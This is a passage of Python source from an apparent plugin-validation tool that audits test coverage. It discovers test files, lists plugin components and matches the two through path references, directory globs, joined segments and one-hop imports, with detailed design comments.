            "— this WARNING does not block the publish.",
            file=rel_path,
        )


# ── Test-coverage audit (issue #155) — advisory, NON-BLOCKING ────────────────
# Generic test-file shapes across the Claude-Code plugin ecosystem (Python
# pytest/unittest + JS/TS jest/vitest/mocha). No runner-name assumptions.
_COVERAGE_TEST_GLOBS: tuple[str, ...] = (
    "test_*.py",
    "*_test.py",
    # Issue #317: the dotted Python form (`helper.test.py`) names a test too.
    "*.test.py",
    "*.test.js",
    "*.test.jsx",
    "*.test.ts",
    "*.test.tsx",
    "*.spec.js",
    "*.spec.jsx",
    "*.spec.ts",
    "*.spec.tsx",
    # Explicit ESM and CommonJS suffixes also name conventional JavaScript tests.
    "*.test.mjs",
    "*.test.cjs",
    "*.spec.mjs",
    "*.spec.cjs",
)

# A hook SCRIPT (testable executable) vs hooks.json / *.md (config + docs).
_COVERAGE_HOOK_SCRIPT_EXTS: frozenset[str] = frozenset(
    {".py", ".sh", ".bash", ".js", ".mjs", ".cjs", ".ts"}
)

# Path segments that never hold the plugin's OWN test suite — skip them during
# test discovery so a vendored/installed package's tests can't be counted as the
# plugin's coverage (nor slow the scan on a huge dependency tree).
_COVERAGE_SKIP_SEGMENTS: frozenset[str] = frozenset(
    {
        ".git",
        ".hg",
        ".svn",
        ".venv",
        "venv",
        "node_modules",
        "site-packages",
        "__pycache__",
        ".tox",
        ".nox",
        ".mypy_cache",
        ".pytest_cache",
        ".ruff_cache",
    }
)

# Runaway guard on the total test-file content read for the content-mention
# fallback. Filename matching stays unbounded (cheap).
#
# This used to be 5 MB and the scan simply STOPPED there, which made the advisory
# LIE about big suites: CPV's own tree is 7.7 MB of tests, so 35% of its test
# files were never read and every component tested only in that tail was reported
# as having "no discoverable test" — a finding that changed with filesystem
# iteration order. The bound now guards runtime WITHOUT inventing findings: the
# scan stops as soon as every component is accounted for, and if the budget is
# genuinely exhausted with components still unmatched, the check says it could
# not determine coverage instead of naming them untested. A truncated scan is
# not evidence of an untested component (the mirror of "cannot check is never a
# pass" — cannot check is not a FAILURE either).
_COVERAGE_CONTENT_SCAN_CAP = 64_000_000

# Top-level-module imports written in either canonical form, ANYWHERE in a file —
# the leading `[ \t]*` is load-bearing, not cosmetic: a dispatcher routinely imports
# its per-language backend LAZILY inside a function body (indented), and that is
# precisely the edge this scan exists to follow. Anchored at a line start so a name
# inside a comment, a docstring, or a string literal is not mistaken for an import.
_COVERAGE_IMPORT_RE = re.compile(
    r"(?m)^[ \t]*(?:from[ \t]+([A-Za-z_]\w*)[ \t]+import\b|import[ \t]+([A-Za-z_]\w*))"
)

# The component ROOTS of the generic Claude-Code layout. A component's root is
# half of its identity: `commands/x.md` and `skills/x/SKILL.md` are DIFFERENT
# components that happen to share a name, and issue #207 measured a repo where
# the command was credited by a test of the same-named skill that never reads
# `commands/` at all — so no assertion anywhere failed if that command broke.
_COVERAGE_COMPONENT_ROOTS: tuple[str, ...] = ("scripts", "hooks", "skills", "commands", "agents")

# Characters that continue a path/module identifier. A needle flanked by one of
# these on either side is part of a LONGER name, not a reference to this
# component (`commands/x` inside `commands/x-ray.md`, or inside `subcommands/x`).
_COVERAGE_NAME_CHARS: frozenset[str] = frozenset("abcdefghijklmnopqrstuvwxyz0123456789_-")

# Directory-ITERATION call tokens. A test whose source enumerates a component
# ROOT covers that root's members BY CONSTRUCTION — that is the shape issue #207
# showed the check was PENALISING: `COMMANDS_ROOT.glob("*.md")` + parametrize
# genuinely asserts six contracts over all 23 commands while naming none of
# them, so a literal-name scan scored it zero and steered authors toward the
# weaker per-name form that silently fails to cover the 24th command.
_COVERAGE_ITER_TOKENS: tuple[str, ...] = (
    ".glob(",
    ".rglob(",
    ".iterdir(",
    ".scandir(",
    "listdir(",
    "walk(",
)

_COVERAGE_ROOT_ALT = "|".join(_COVERAGE_COMPONENT_ROOTS)

# `NAME = <expr>` — the binding a test uses for its component root.
_COVERAGE_ASSIGN_RE = re.compile(r"(?m)^[ \t]*([A-Za-z_]\w*)[ \t]*=[ \t]*(.+)$")
# Every quoted literal on one line; only the LAST one is the path's tail, which
# is what keeps `SKILL_MENUS_DIR = ROOT / "skills" / "x" / "menus"` from being
# read as the skills root (verified against CPV's own suite: without the
# last-segment rule, three test files were credited with globbing a root they
# only reach THROUGH — a reference dir, a per-skill subdir, and a fixture path
# inside a string literal).
_COVERAGE_QUOTED_RE = re.compile(r"""["']([^"'\n]*)["']""")
# `(root / "commands").glob(...)` / `Path("skills").iterdir()` — the root named
# inline, with no variable to resolve.
_COVERAGE_ROOT_EXPR_ITER_RE = re.compile(
    rf"""["'](?P<root>{_COVERAGE_ROOT_ALT})["']\s*\)?\s*\.\s*(?:glob|rglob|iterdir|scandir)\s*\(""",
    re.IGNORECASE,
)
# `.glob("commands/*.md")` — the root named inside the PATTERN.
_COVERAGE_ROOT_PATTERN_ITER_RE = re.compile(
    rf"""\.\s*(?:glob|rglob)\s*\(\s*[A-Za-z]*["'](?:\./)?(?P<root>{_COVERAGE_ROOT_ALT})/""",
    re.IGNORECASE,
)
# `.glob("*/SKILL.md")` — unambiguously an enumeration of skills whatever the
# receiver is called, and the single most common way a suite walks them.
_COVERAGE_SKILL_MD_GLOB_RE = re.compile(
    r"""\.\s*(?:glob|rglob)\s*\(\s*[A-Za-z]*["'][^"']*\*[^"']*/skill\.md["']""",
    re.IGNORECASE,
)


def _coverage_path_needle_in(text: str, needle: str) -> bool:
    """True if ``needle`` occurs in ``text`` as a WHOLE path reference.

    Plain ``in`` would let `commands/x` match inside `commands/x-ray.md` and let
    `subcommands/x` credit `commands/x`. Both flanks must therefore be
    something other than a name character. Checked per OCCURRENCE, not on the
    first hit only: a benign earlier occurrence must not hide a real one.
    """
    start = 0
    width = len(needle)
    while True:
        i = text.find(needle, start)
        if i < 0:
            return False
        before = text[i - 1] if i else ""
        after = text[i + width] if i + width < len(text) else ""
        if before not in _COVERAGE_NAME_CHARS and after not in _COVERAGE_NAME_CHARS:
            return True
        start = i + width


# Issue #310 E: a path built from quoted segments (`path.join(root, "commands", "x.md")`,
# `os.path.join(...)`, `Path("commands", "x.md")`, `ROOT / "commands" / "x.md"`) names
# `commands/x.md` without ever spelling it. Only CONSECUTIVE literal segments are joined:
# a variable between them breaks the run, so nothing is guessed.
# One level of nested call is allowed inside the argument list, so the common
# `os.path.join(os.path.dirname(__file__), "commands", "x.md")` shape is read; a nested
# call is a non-literal argument and only breaks the run.
_COVERAGE_JOIN_CALL_RE = re.compile(
    r"(?:\bpath\.(?:join|resolve)|\bos\.path\.join|\bposixpath\.join|\b(?:pure)?(?:posix)?path)\s*"
    r"\(((?:[^()]|\([^()]*\))*)\)"
)
_COVERAGE_LITERAL_ARG_RE = re.compile(r"""^\s*(["\x27`])([^"\x27`\n$]*)\1\s*$""")
_COVERAGE_SLASH_CHAIN_RE = re.compile(r"""(?:/\s*["\x27][^"\x27\n]+["\x27]\s*){2,}""")
_COVERAGE_QUOTED_SEGMENT_RE = re.compile(r"""["\x27]([^"\x27\n]+)["\x27]""")


def _coverage_joined_segment_paths(text: str) -> str:
    """Extra lines, one per run of 2+ consecutive quoted path segments in ``text``, joined by "/".

    Issue #310 E. Appended to a test file text before matching, so the boundary-checked
    path needles see `commands/x.md`. An f-string over a literal tuple is rendered by
    ``_coverage_fstring_loop_paths`` instead.
    """
    joined: list[str] = []
    for call in _COVERAGE_JOIN_CALL_RE.finditer(text):
        run: list[str] = []
        for arg in call.group(1).split(","):
            lit = _COVERAGE_LITERAL_ARG_RE.match(arg)
            if lit:
                run.append(lit.group(2))
                continue
            if len(run) >= 2:
                joined.append("/".join(run))
            run = []
        if len(run) >= 2:
            joined.append("/".join(run))
    for chain in _COVERAGE_SLASH_CHAIN_RE.finditer(text):
        joined.append("/".join(_COVERAGE_QUOTED_SEGMENT_RE.findall(chain.group(0))))
    return "\n".join(joined)


# Issue #310 E (second shape): `for skill in ("a", "b"): p = ROOT / f"skills/{skill}/SKILL.md"` names
# skills/a and skills/b without ever spelling them. Only a Python f-string whose EVERY placeholder is the bare
# loop variable is rendered, and only with the literal string values that variable provably takes: a literal
# tuple/list/set, a module-level constant holding one, or a single-name pytest.mark.parametrize value list. Any
# other placeholder, a conversion or a format spec leaves the f-string unrendered, so nothing is guessed and a
# value absent from the literal never credits a component.
_COVERAGE_FSTRING_RENDER_CAP = 5000


def _coverage_str_values(node: object) -> list[str] | None:
    """The string constants of a literal tuple/list/set, or None when any element is not a string constant."""
    import ast as _ast

    if not isinstance(node, (_ast.Tuple, _ast.List, _ast.Set)) or not node.elts:
        return None
    values: list[str] = []
    for elt in node.elts:
        if not (isinstance(elt, _ast.Constant) and isinstance(elt.value, str)):
            return None
        values.append(elt.value)
    return values


# Cheap gate before any parse: a single-line f-string literal holding both a placeholder and a "/" (every path
# needle holds a "/"). The caller lowercases the text, so the prefix letters are lowercase.
_COVERAGE_PATH_FSTRING_RE = re.compile(r"""(?<![a-z0-9_])(?:r?f|fr)(["\x27])[^"\x27\n]*?(?:\{[^"\x27\n]*/|/[^"\x27\n]*\{)""")


def _coverage_fstring_loop_paths(text: str) -> str:
    """Extra lines: each f-string inside a loop rendered over the literal values of its loop variable (#310 E).

    A name bound more than once anywhere in the module (a constant rebound later, a local or parameter of the
    same name, two names that collide after the caller lowercased the text) is not a provable constant and is
    dropped; a loop whose body assigns its own loop variable is not rendered. Not handled: tuple-unpacking loop
    targets, an f-string with two loop variables (nested loops) and triple-quoted f-strings.
    """
    if _COVERAGE_PATH_FSTRING_RE.search(text) is None:
        return ""
    import ast as _ast

    try:
        tree = _ast.parse(text)
    except (SyntaxError, ValueError, RecursionError, MemoryError):
        return ""
    binds: dict[str, int] = {}
    for node in _ast.walk(tree):
        if isinstance(node, _ast.Name) and isinstance(node.ctx, (_ast.Store, _ast.Del)):
            binds[node.id] = binds.get(node.id, 0) + 1
        elif isinstance(node, _ast.arg):
            binds[node.arg] = binds.get(node.arg, 0) + 1
        elif isinstance(node, (_ast.FunctionDef, _ast.AsyncFunctionDef, _ast.ClassDef)):
            binds[node.name] = binds.get(node.name, 0) + 1
        elif isinstance(node, _ast.alias):
            bound = node.asname or node.name.split(".")[0]
            binds[bound] = binds.get(bound, 0) + 1
        elif isinstance(node, (_ast.Global, _ast.Nonlocal)):
            for bound in node.names:
                binds[bound] = binds.get(bound, 0) + 1
    constants: dict[str, list[str]] = {}
    for stmt in tree.body:
        targets = stmt.targets if isinstance(stmt, _ast.Assign) else [stmt.target] if isinstance(stmt, _ast.AnnAssign) else []
        values = _coverage_str_values(getattr(stmt, "value", None)) if targets else None
        if values is not None:
            for target in targets:
                if isinstance(target, _ast.Name) and binds.get(target.id) == 1:
                    constants[target.id] = values

    def literal_values(node: object) -> list[str] | None:
        values = _coverage_str_values(node)
        if values is None and isinstance(node, _ast.Name):
            values = constants.get(node.id)
        return values

    def rebinds(scope: list[object], name: str) -> bool:
        return any(
            isinstance(node, _ast.Name) and node.id == name and isinstance(node.ctx, (_ast.Store, _ast.Del))
            for sub in scope
            for node in _ast.walk(sub)  # type: ignore[arg-type]
        )

    rendered: list[str] = []

    def render(scope: list[object], name: str, values: list[str]) -> None:
        if rebinds(scope, name):
            return
        for sub in scope:
            for node in _ast.walk(sub):  # type: ignore[arg-type]
                if not isinstance(node, _ast.JoinedStr):
                    continue
                parts: list[str | None] = []
                for piece in node.values:
                    if isinstance(piece, _ast.Constant) and isinstance(piece.value, str):
                        parts.append(piece.value)
                    elif (
                        isinstance(piece, _ast.FormattedValue)
                        and isinstance(piece.value, _ast.Name)
                        and piece.value.id == name
                        and piece.conversion == -1
                        and piece.format_spec is None
                    ):
                        parts.append(None)
                    else:
                        break
                else:
                    if None in parts:
                        for value in values:
                            if len(rendered) >= _COVERAGE_FSTRING_RENDER_CAP:
                                return
                            rendered.append("".join(value if part is None else part for part in parts))

    for node in _ast.walk(tree):
        if isinstance(node, (_ast.For, _ast.AsyncFor)) and isinstance(node.target, _ast.Name):
            values = literal_values(node.iter)
            if values:
                render(list(node.body), node.target.id, values)
        elif isinstance(node, (_ast.ListComp, _ast.SetComp, _ast.GeneratorExp)) and len(node.generators) == 1:
            gen = node.generators[0]
            if isinstance(gen.target, _ast.Name):
                values = literal_values(gen.iter)
                if values:
                    render([node.elt], gen.target.id, values)
        elif isinstance(node, (_ast.FunctionDef, _ast.AsyncFunctionDef)):
            for deco in node.decorator_list:
                if (
                    isinstance(deco, _ast.Call)
                    and isinstance(deco.func, _ast.Attribute)
                    and deco.func.attr == "parametrize"
                    and len(deco.args) >= 2
                    and isinstance(deco.args[0], _ast.Constant)
                    and isinstance(deco.args[0].value, str)
                    and deco.args[0].value.strip().isidentifier()
                ):
                    values = literal_values(deco.args[1])
                    if values:
                        render(list(node.body), deco.args[0].value.strip(), values)
    return "\n".join(rendered)


def _coverage_relative_import_tokens(plugin_root: Path, test_files: list[Path], wanted: set[str]) -> set[str]:
    """Path needles in ``wanted`` that a test reaches through a RELATIVE import (issue #310 A).

    Each relative import / require / dynamic import of a test file is resolved
    against the test file folder with _resolve_js_relative_specifier (literal path,
    emitted .js -> .ts source, suffix and index variants, never outside the plugin
    root); the resolved file credits its own root-relative needle only. Credit is
    additive: a budget stop (_COVERAGE_CONTENT_SCAN_CAP) only withholds credit, it
    never hides a finding.
    """
    if not wanted:
        return set()
    root_resolved = plugin_root.resolve()
    credited: set[str] = set()
    total = 0
    for tf in test_files:
        if total >= _COVERAGE_CONTENT_SCAN_CAP or credited >= wanted:
            break
        try:
            text = tf.read_text(encoding="utf-8", errors="ignore")
        except OSError:
            continue
        total += len(text)
        for match in _JS_RELATIVE_SPECIFIER_RE.finditer(text):
            resolved = _resolve_js_relative_specifier(tf.parent, match.group(1), root_resolved)
            if resolved is None:
                continue
            needle = resolved.relative_to(root_resolved).with_suffix("").as_posix().lower()
            if needle in wanted:
                credited.add(needle)
    return credited


def _coverage_path_is_vendored(path: Path, root: Path) -> bool:
    """True if any segment of ``path`` (relative to ``root``) is a vendored /
    build / VCS directory that never holds the plugin's own test suite."""
    try:
        rel = path.relative_to(root)
    except ValueError:
        return False
    return any(seg in _COVERAGE_SKIP_SEGMENTS for seg in rel.parts)


def _coverage_drop_unshipped(paths: list[Path], root: Path) -> tuple[list[Path], int]:
    """Drop paths git proves are not part of the published artifact.

    Returns ``(kept, dropped_count)``. This removes DEAD COPIES that are
    indistinguishable from live ones by content alone: safe-delete staging
    (``.trashcan/``), archived scratch under a gitignored ``*_dev/`` tree, and a
    second CHECKOUT of the same repo under ``.claude/worktrees/``. Each holds
    real files with real frontmatter, so no parser can tell them from the live
    article — only a population rule can, and the honest population rule is
    "does git say this ships?", not a list of directory names. Naming
    conventions are this author's, and CPV validates everyone's plugins.

    Measured on CPV's own tree: 7 such test files, all untracked AND gitignored.
    They credited no component today, but a DEAD test file crediting a live
    component is the FN direction — it mutes the advisory silently — and the
    reported suite size was overstated by 7 either way.

    ANTI-EVASION, inherited from v2.126.26: a ``tracked + gitignored`` file
    still ships in ``git archive``, so ``gitignored_unshipped_paths`` excludes
    it from this set and it is KEPT. Without git the set is ``None`` and nothing
    is dropped — the present tree IS the artifact.
    """
    unshipped = gitignored_unshipped_paths(root)
    if not unshipped:
        return paths, 0
    kept: list[Path] = []
    for p in paths:
        try:
            rel = p.relative_to(root).as_posix()
        except ValueError:
            kept.append(p)
            continue
        if not path_is_unshipped(rel, unshipped):
            kept.append(p)
    return kept, len(paths) - len(kept)


# Issue #310 D: folder names that hold a test suite and its support files.
_COVERAGE_TEST_DIR_SEGMENTS: frozenset[str] = frozenset({"tests", "test", "__tests__"})


def _coverage_is_hook_test_support(hook: Path, hooks_dir: Path) -> bool:
    """True if ``hook`` sits under a tests/test/__tests__ folder of ``hooks_dir``."""
    try:
        parents = hook.relative_to(hooks_dir).parts[:-1]
    except ValueError:
        return False
    return any(part.lower() in _COVERAGE_TEST_DIR_SEGMENTS for part in parents)


# Lane C review C8: a whitespace / quote / shell-punctuation delimited token. One character
# class with `+`, so finditer is linear (no nested or adjacent quantifiers, see C2).
_COVERAGE_PATH_TOKEN_RE = re.compile(r"[^\s\"\x27`()<>,;=|&]+")

def _coverage_referenced_hook_support(plugin_root: Path, hooks_dir: Path, hook_candidates: list[Path]) -> set[Path]:
    """The hook test-support files something OUTSIDE the test suite references (issue #310 D guard).

    Reference text: every file of the plugin that is not test code (not under a
    tests/test/__tests__ folder anywhere, not matching a test glob), vendored/VCS trees
    skipped: hooks.json, .claude-plugin/, scripts/, bin/, git-hooks/, docs included. A
    support file is referenced when its path from its first test folder without suffix
    (``tests/lib``) occurs in that text as a plain lowercase substring: wider than an
    exact match on purpose, so any doubt keeps the file listed. Fails closed: an
    unreadable source or a text beyond _COVERAGE_CONTENT_SCAN_CAP returns every support
    file (all stay listed). The normalized form of each path token with a `//` or `/.`
    segment is matched too (Lane C review C8). A file whose resolved path leaves the plugin
    root is skipped, unread (Lane C review S1). Residuals: a reference built at runtime (a
    computed path) is not seen; a reference only held in an out-of-root symlink is not seen.
    """
    support = [h for h in hook_candidates if _coverage_is_hook_test_support(h, hooks_dir)]
    if not support:
        return set()
    sources: list[Path] = []
    for dirpath, dirnames, filenames in os.walk(plugin_root):
        dirnames[:] = sorted(
            d for d in dirnames if d not in _COVERAGE_SKIP_SEGMENTS and d.lower() not in _COVERAGE_TEST_DIR_SEGMENTS
        )
        for name in sorted(filenames):
            if not any(fnmatch.fnmatchcase(name, g) for g in _COVERAGE_TEST_GLOBS):
                sources.append(Path(dirpath) / name)
    # Lane C review S1: the size is checked BEFORE the read (a huge file is never loaded), the
    # read is bounded (a file that grows after the stat cannot overrun the cap), and a file
    # whose RESOLVED path leaves the plugin root (a symlink to a host file) is skipped: it is
    # not plugin text and is never read. Bytes are counted, never fewer than the decoded
    # characters, so the cap is reached no later than before; over the cap, an unreadable
    # file or an unresolvable path fails closed as before (every support file stays listed).
    try:
        root_resolved = plugin_root.resolve()
    except (OSError, RuntimeError):
        return set(support)
    parts: list[str] = []
    total = 0
    for src in sources:
        if not src.is_file():
            continue
        try:
            if not src.resolve().is_relative_to(root_resolved):
                continue
            remaining = _COVERAGE_CONTENT_SCAN_CAP - total
            if src.stat().st_size > remaining:
                return set(support)
            with src.open("rb") as fh:
                raw = fh.read(remaining + 1)
        except (OSError, RuntimeError, ValueError):
            return set(support)
        if len(raw) > remaining:
            return set(support)
        total += len(raw)
        parts.append(raw.decode("utf-8", errors="ignore").lower())
    ref_text = "\n".join(parts)
    # Lane C review C8: `hooks/tests//runtime.sh` or `hooks/tests/./runtime.sh` names the same
    # file, so the normalized form of every path token with a `//` or `/.` segment is added
    # (posixpath.normpath). Only ADDS text: a "referenced" file is the stricter side.
    normalized = {
        posixpath.normpath(tok)
        for tok in (m.group(0) for m in _COVERAGE_PATH_TOKEN_RE.finditer(ref_text))
        if "//" in tok or "/." in tok
    }
    if normalized:
        ref_text += "\n" + "\n".join(sorted(normalized))
    # The key starts at the FIRST test folder (hooks/sub/tests/x.ts -> "tests/x"), so a
    # sibling import ("./tests/x") and a full path ("hooks/sub/tests/x") both match.
    referenced: set[Path] = set()
    for h in support:
        rel_parts = h.relative_to(hooks_dir).with_suffix("").parts
        first = next(i for i, p in enumerate(rel_parts) if p.lower() in _COVERAGE_TEST_DIR_SEGMENTS)
        if "/".join(rel_parts[first:]).lower() in ref_text:
            referenced.add(h)
    return referenced


def _coverage_enumerate_components(plugin_root: Path) -> list[tuple[str, str, str]]:
    """Testable components as (display-path, component ROOT, reference needle).

    Mirrors the per-directory glob idiom of validate_scripts/validate_commands/
    validate_agents/validate_hooks/validate_skills (there is no shared
    enumeration helper — each inlines its own glob).

    THE NEEDLE IS KIND-SCOPED, which is the #207 fix. A component is credited by
    a reference to ITS OWN kind and path — `commands/x.md` by `commands/x`, a
    skill by `skills/x` — never by a bare `x` that a same-named component of a
    different kind owns. Measured: `commands/maintainer-config-lint.md` was
    counted as tested because a SKILL contract test listed the string
    `"maintainer-config-lint"`, in a file that never reads `commands/` at all.
    A repo could reach "0 untested" that way with its whole command surface
    unguarded, which is the failure the check exists to prevent.

    ``scripts/*.py`` is the ONE deliberate exception: a Python module's canonical
    reference IS its import name, so `import cpv_fix_ledger` — not
    `"scripts/cpv_fix_ledger"` — is what a real test of it contains. Scoping
    scripts to a path form would report every unit-tested module as untested,
    and would silently kill the one-hop dispatcher credit (v5.1.1) that is built
    on the same module-name identity.
    """
    components: list[tuple[str, str, str]] = []

    scripts_dir = plugin_root / "scripts"
    if scripts_dir.is_dir():
        for py in sorted(scripts_dir.glob("*.py")):
            # Module identity, not a path — see the docstring.
            components.append((str(py.relative_to(plugin_root)), "scripts", py.stem.lower()))

    hooks_dir = plugin_root / "hooks"
    if hooks_dir.is_dir():
        hook_candidates: list[Path] = []
        for hook in sorted(hooks_dir.rglob("*")):
            if (
                hook.is_file()
                and hook.suffix.lower() in _COVERAGE_HOOK_SCRIPT_EXTS
                # Gap-report item A7 (mods): hooks/register.test.ts matches the .ts script ext
                # AND _COVERAGE_TEST_GLOBS; a test file is not a testable component, so listing
                # it as "untested" is circular. Native `claude plugin validate` 2.1.332 passes it.
                and not any(fnmatch.fnmatchcase(hook.name, g) for g in _COVERAGE_TEST_GLOBS)
                and not _coverage_path_is_vendored(hook, plugin_root)
            ):
                hook_candidates.append(hook)
        # Issue #310 D: a file under a tests/test/__tests__ folder of hooks/ is test
        # support (fixtures, mocks), not a runtime hook. Guard (a skip must never hide a
        # runtime hook placed there): it stays a component when hooks.json, the manifest
        # or a non-test hook file references it.
        support_referenced = _coverage_referenced_hook_support(plugin_root, hooks_dir, hook_candidates)
        for hook in hook_candidates:
            if _coverage_is_hook_test_support(hook, hooks_dir) and hook not in support_referenced:
                continue
            rel = hook.relative_to(plugin_root)
            components.append(
                (str(rel), "hooks", rel.with_suffix("").as_posix().lower())
            )

    skills_dir = plugin_root / "skills"
    if skills_dir.is_dir():
        # A skill's identity is its directory name, not the literal "SKILL", so
        # the needle is the DIRECTORY — which `skills/x/SKILL.md`,
        # `skills/x/references/y.md` and a bare `skills/x` all contain.
        for skill_md in sorted(skills_dir.glob("*/SKILL.md")):
            components.append(
                (
                    str(skill_md.relative_to(plugin_root)),
                    "skills",
                    skill_md.parent.relative_to(plugin_root).as_posix().lower(),
                )
            )

    for comp_dir_name in ("commands", "agents"):
        comp_dir = plugin_root / comp_dir_name
        if comp_dir.is_dir():
            for md in sorted(comp_dir.glob("*.md")):
                rel = md.relative_to(plugin_root)
                # `commands/x` is a prefix of `commands/x.md`, so one needle
                # covers both spellings a test might use.
                components.append(
                    (str(rel), comp_dir_name, rel.with_suffix("").as_posix().lower())
                )

    return components


def _coverage_globbed_roots(test_files: list[Path]) -> tuple[set[str], bool]:
    """Component roots the suite ENUMERATES, and whether the scan completed.

    Returns ``(roots, complete)``. A test whose source globs / iterates
    ``commands/`` asserts over every command that exists — including one added
    tomorrow — so it covers that root's members by construction. Crediting it is
    the #207 under-credit half: without this, the check gives ZERO to the
    table-driven form and full marks to a hand-maintained list of literal names,
    i.e. it rewards the construction that silently fails to cover the next
    component added. A real commit measured that inversion: replacing a stale
    24-name list with a filesystem glob raised coverage from 24 to 32 skills and
    moved this advisory 16 -> 29 "untested".

    Detection is line-scoped with one file-scoped variable pass:

    * a variable whose assignment's LAST quoted segment is a root name, used on
      a line that iterates (``COMMANDS_ROOT.glob("*.md")``);
    * the root named inline on the iterating line (``(p / "skills").iterdir()``);
    * the root named inside the pattern (``.glob("commands/*.md")``);
    * the unambiguous ``*/SKILL.md`` skills walk.

    It deliberately errs toward CREDITING, like the rest of this check: a glob
    over a root built as a temp FIXTURE is indistinguishable from one over the
    shipped tree without executing the test, and the honest bias for an advisory
    is to under-warn rather than to accuse.
    """
    found: set[str] = set()
    scanned = 0
    for tf in test_files:
        if len(found) == len(_COVERAGE_COMPONENT_ROOTS):
            return found, True
        if scanned >= _COVERAGE_CONTENT_SCAN_CAP:
            return found, False
        try:
            src = tf.read_text(encoding="utf-8", errors="ignore")
        except OSError:
            continue  # best-effort, exactly like the content scan
        scanned += len(src)
        if not any(tok in src for tok in _COVERAGE_ITER_TOKENS):
            continue

        root_vars: dict[str, set[str]] = {}
        for match in _COVERAGE_ASSIGN_RE.finditer(src):
            quoted = _COVERAGE_QUOTED_RE.findall(match.group(2))
            if not quoted:
                continue
            tail = quoted[-1].rstrip("/").rsplit("/", 1)[-1].lower()
            if tail in _COVERAGE_COMPONENT_ROOTS:
                root_vars.setdefault(match.group(1), set()).add(tail)

        for line in src.splitlines():
            if not any(tok in line for tok in _COVERAGE_ITER_TOKENS):
                continue
            for match in _COVERAGE_ROOT_EXPR_ITER_RE.finditer(line):
                found.add(match.group("root").lower())
            for match in _COVERAGE_ROOT_PATTERN_ITER_RE.finditer(line):
                found.add(match.group("root").lower())
            if _COVERAGE_SKILL_MD_GLOB_RE.search(line):
                found.add("skills")
            for var, roots in root_vars.items():
                if re.search(rf"\b{re.escape(var)}\b", line):
                    found |= roots
    return found, True


def _coverage_discover_tests(plugin_root: Path) -> tuple[list[Path], int]:
    """(test files, count dropped as not-shipped).

    Conventional filename patterns anywhere under the plugin, excluding
    vendored/installed-package trees AND dead copies git proves do not ship
    (see ``_coverage_drop_unshipped``) — so neither an installed package's
    tests nor a deleted one in safe-delete staging can be credited as this
    plugin's coverage.
    """
    test_files: list[Path] = []
    seen: set[Path] = set()
    for pattern in _COVERAGE_TEST_GLOBS:
        for tf in plugin_root.rglob(pattern):
            if tf.is_file() and tf not in seen and not _coverage_path_is_vendored(tf, plugin_root):
                seen.add(tf)
                test_files.append(tf)
    return _coverage_drop_unshipped(test_files, plugin_root)


def _coverage_test_blobs(test_files: list[Path]) -> tuple[str, str]:
    """(filename-blob, bounded-content-blob), both lowercased, for matching.

    Kept for callers that want the raw blobs. Prefer
    ``_coverage_match_tokens``: this concatenation is bounded by BYTES, so on a
    suite larger than the cap it silently drops the tail, and a component tested
    only there looks untested.
    """
    name_blob = "\n".join(tf.name.lower() for tf in test_files)
    content_parts: list[str] = []
    total = 0
    for tf in test_files:
        if total >= _COVERAGE_CONTENT_SCAN_CAP:
            break
        try:
            text = tf.read_text(encoding="utf-8", errors="ignore").lower()
        except OSError:
            continue
        content_parts.append(text)
        total += len(text)
    return name_blob, "\n".join(content_parts)


def _coverage_match_tokens(
    test_files: list[Path],
    tokens: set[str],
    *,
    path_tokens: frozenset[str] | set[str] = frozenset(),
) -> tuple[set[str], bool]:
    """Which ``tokens`` the suite mentions, and whether the scan COMPLETED.

    Returns ``(matched, complete)``. ``complete`` is False only when the byte
    budget ran out with tokens still unmatched — in that case the caller must
    NOT report those tokens as untested, because it did not look at every file.

    A token listed in ``path_tokens`` is a PATH reference (`commands/x`) and is
    matched with identifier boundaries so it cannot be satisfied by a longer
    name that merely contains it; everything else keeps plain substring
    semantics, which is what a Python module stem needs.

    Scanning per-token instead of concatenating one giant blob is what makes the
    budget a runtime guard rather than a source of false findings: the loop drops
    each token the moment it is seen and stops as soon as none remain, so a
    healthy suite is fully accounted for after only as many files as it takes.
    Read errors are swallowed (best-effort, never crashes the run) but they do
    NOT count as a completed look at that file.
    """
    remaining = set(tokens)
    matched: set[str] = set()
    total = 0
    for tf in test_files:
        if not remaining:
            return matched, True
        if total >= _COVERAGE_CONTENT_SCAN_CAP:
            return matched, False
        try:
            text = tf.read_text(encoding="utf-8", errors="ignore").lower()
        except OSError:
            continue
        total += len(text)
        # Issue #310 E: also match paths spelled as joined quoted segments. Appended
        # after the budget count, so the cap still measures the bytes actually read.
        joined = _coverage_joined_segment_paths(text)
        if str(tf).lower().endswith(".py"):
            # Issue #310 E: an f-string over a literal tuple (parsed from the lowercased text, which is
            # still valid Python for this purpose and matches the lowercased needles).
            rendered = _coverage_fstring_loop_paths(text)
            if rendered:
                joined = f"{joined}\n{rendered}" if joined else rendered
        if joined:
            text = text + "\n" + joined
        hit = {
            tok
            for tok in remaining
            if (_coverage_path_needle_in(text, tok) if tok in path_tokens else tok in text)
        }
        if hit:
            matched |= hit
            remaining -= hit
    return matched, True


def _coverage_indirect_python_tokens(
    plugin_root: Path, name_blob: str, content_blob: str
) -> set[str]:
    """Tokens for ``scripts/*.py`` modules reached ONE HOP from a directly-named one.

    A suite that drives a dispatcher (``from cpv_skillaudit_native import
    scan_content``) genuinely exercises the per-language backend the dispatcher
    imports — but the backend's own name never appears in the test, so the
    filename/content match alone reports a well-tested module as untested. This
    credits a module that a DIRECTLY-named module imports.

    ONE hop, deliberately. That is the depth at which "the suite drives a facade
    over this module" is still a fair claim. Full transitive closure would credit
    nearly every module in a cohesive package and make the advisory vacuous — and
    an advisory that can never fire is worth exactly as much as no advisory.

    Errs toward CREDITING (under-warning), matching this check's stated bias: a
    missed warning is a quiet gap, whereas telling an author their tested module is
    untested spends the credibility the advisory needs to be worth reading.
    """
    scripts_dir = plugin_root / "scripts"
    if not scripts_dir.is_dir():
        return set()

    # stem -> path, for the sibling set an import can resolve against.
    modules = {py.stem.lower(): py for py in scripts_dir.glob("*.py")}
    if not modules:
        return set()

    indirect: set[str] = set()
    scanned = 0
    for stem, path in sorted(modules.items()):
        # Only a module the suite NAMES can lend its coverage onward.
        if stem not in name_blob and stem not in content_blob:
            continue
        # Bounded like the test-content blob above: this is an ADVISORY check, so
        # it must never become the expensive part of a scan on a huge plugin.
        # Sorted iteration keeps which modules get scanned deterministic when the
        # cap bites, so the advisory cannot flap between runs.
        if scanned >= _COVERAGE_CONTENT_SCAN_CAP:
            break
        try:
            source = path.read_text(encoding="utf-8", errors="ignore")
        except OSError:
            continue  # best-effort, exactly like the content blob above
        scanned += len(source)
        for from_mod, plain_mod in _COVERAGE_IMPORT_RE.findall(source):
            imported = (from_mod or plain_mod).lower()
